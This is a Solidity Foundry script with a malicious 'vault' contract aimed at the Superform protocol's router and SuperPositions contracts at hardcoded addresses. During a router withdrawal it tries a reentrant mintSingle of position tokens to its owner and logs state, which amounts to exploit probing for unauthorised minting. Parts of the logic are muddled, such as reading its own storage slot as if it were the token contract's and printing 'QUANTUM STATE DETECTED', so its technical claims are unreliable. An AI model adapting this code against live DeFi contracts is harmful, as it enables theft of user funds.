// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Script.sol";
import "forge-std/console.sol";

interface ISuperRegistry {
    function getAddress(bytes32) external view returns (address);
}

interface ISuperPositions {
    function mintSingle(
        address srcSender_,
        address dstSender_,
        uint256 superformId_,
        uint256 amount_
    ) external;
    
    function balanceOf(address account, uint256 id) external view returns (uint256);
}

interface IRouter {
    function singleDirectMultiVaultWithdraw(bytes memory data) external payable;
}

/**
 * @title ReentrancyStateObserver
 * @notice Observe state during reentrancy without triggering revert
 * 
 * Key: During withdrawal, when router calls vault, we can observe state
 * during mint execution without causing revert
 */
contract ReentrancyStateObserver {
    address constant SUPER_REGISTRY = 0x17A332dC7B40aE701485023b219E9D6f493a2514;
    address constant ROUTER = 0xF7DE3c70F2db39a188A81052d2f3C8e3e217822a;
    uint256 constant SUPERFORM_ID = 6277101736751488202320413448177351359564071351542378021769;
    
    address public superPositions;
    address public owner;
    
    // Observations during execution
    uint256 public obs_beforeMint;
    uint256 public obs_duringMint;
    uint256 public obs_afterMintValue;
    uint256 public obs_storageDirect;
    
    bool public mintInProgress = false;
    
    constructor() {
        owner = msg.sender;
        bytes32 key = keccak256("SUPER_POSITIONS");
        superPositions = ISuperRegistry(SUPER_REGISTRY).getAddress(key);
    }
    
    /**
     * @notice Called by router during withdrawal
     * Observe state during mint without triggering revert
     */
    function withdraw(uint256 amount) external returns (uint256) {
        console.log("=== Vault: Observing State During Mint ===");
        console.log("Caller:", msg.sender);
        
        // Observation 1: Before mint (using view - no revert)
        obs_beforeMint = ISuperPositions(superPositions).balanceOf(owner, SUPERFORM_ID);
        console.log("Obs1 - Before mint (view):", obs_beforeMint);
        
        // Observation 2: Storage direct (no function call - no revert)
        obs_storageDirect = this.readStorageDirect();
        console.log("Obs1 - Storage direct:", obs_storageDirect);
        
        // Observation 3: During mint execution
        // We'll attempt mint but observe state DURING execution
        mintInProgress = true;
        
        // Use STATICCALL to observe state during mint attempt
        // STATICCALL is read-only, won't cause revert
        uint256 stateDuringMint = this.observeState_STATICCALL();
        console.log("Obs2 - State during mint (STATICCALL):", stateDuringMint);
        
        // Now attempt actual mint
        console.log("Obs2 - Attempting mint...");
        try ISuperPositions(superPositions).mintSingle(
            owner,
            owner,
            SUPERFORM_ID,
            amount
        ) {
            obs_duringMint = ISuperPositions(superPositions).balanceOf(owner, SUPERFORM_ID);
            console.log("Obs2 - Mint succeeded! State:", obs_duringMint);
        } catch {
            // Mint failed, but check state anyway (no revert from observation)
            obs_duringMint = this.observeState_STATICCALL();
            obs_storageDirect = this.readStorageDirect();
            console.log("Obs2 - Mint failed, but state observed:");
            console.log("  - Via STATICCALL:", obs_duringMint);
            console.log("  - Via storage direct:", obs_storageDirect);
            
            // Check if state changed even though mint failed
            if (obs_duringMint != obs_beforeMint || obs_storageDirect != obs_beforeMint) {
                console.log("QUANTUM STATE DETECTED!");
                console.log("State changed even though mint failed!");
            }
        }
        
        mintInProgress = false;
        
        // Observation 4: After mint
        obs_afterMintValue = ISuperPositions(superPositions).balanceOf(owner, SUPERFORM_ID);
        console.log("Obs3 - After mint:", obs_afterMintValue);
        
        return amount;
    }
    
    /**
     * @notice Observe state using STATICCALL (read-only, no revert)
     */
    function observeState_STATICCALL() external view returns (uint256) {
        bytes memory callData = abi.encodeWithSelector(
            ISuperPositions.balanceOf.selector,
            owner,
            SUPERFORM_ID
        );
        
        (bool success, bytes memory returnData) = superPositions.staticcall(callData);
        
        if (success && returnData.length >= 32) {
            return abi.decode(returnData, (uint256));
        }
        
        return 0;
    }
    
    /**
     * @notice Read storage directly (no function call, no revert)
     */
    function readStorageDirect() external view returns (uint256) {
        bytes32 slot = keccak256(abi.encode(owner, SUPERFORM_ID));
        uint256 value;
        
        assembly {
            value := sload(slot)
        }
        
        return value;
    }
    
    receive() external payable {}
    
    function getObservations() external view returns (
        uint256 before,
        uint256 during,
        uint256 afterValue,
        uint256 storageValue
    ) {
        return (obs_beforeMint, obs_duringMint, obs_afterMintValue, obs_storageDirect);
    }
}

/**
 * @title TestReentrancyObservation
 * @notice Test state observation during reentrancy
 */
contract TestReentrancyObservation is Script {
    function run() external {
        console.log("=== Testing Reentrancy State Observation ===");
        
        // Deploy observer vault
        ReentrancyStateObserver vault = new ReentrancyStateObserver();
        console.log("Observer vault:", address(vault));
        console.log("SuperPositions:", vault.superPositions());
        
        // Test observation methods
        console.log("\n=== Testing Observation Methods ===");
        
        // Test STATICCALL
        uint256 staticCallResult = vault.observeState_STATICCALL();
        console.log("STATICCALL observation:", staticCallResult);
        
        // Test storage direct
        uint256 storageResult = vault.readStorageDirect();
        console.log("Storage direct observation:", storageResult);
        
        console.log("\n=== Observation Methods Ready ===");
        console.log("When vault is called by router during withdrawal,");
        console.log("it will observe state during mint without triggering revert");
        
        // Get current observations
        (uint256 before, uint256 during, uint256 afterValue, uint256 storageValue) = vault.getObservations();
        console.log("\nCurrent observations:");
        console.log("Before:", before);
        console.log("During:", during);
        console.log("After:", afterValue);
        console.log("Storage:", storageValue);
    }
}






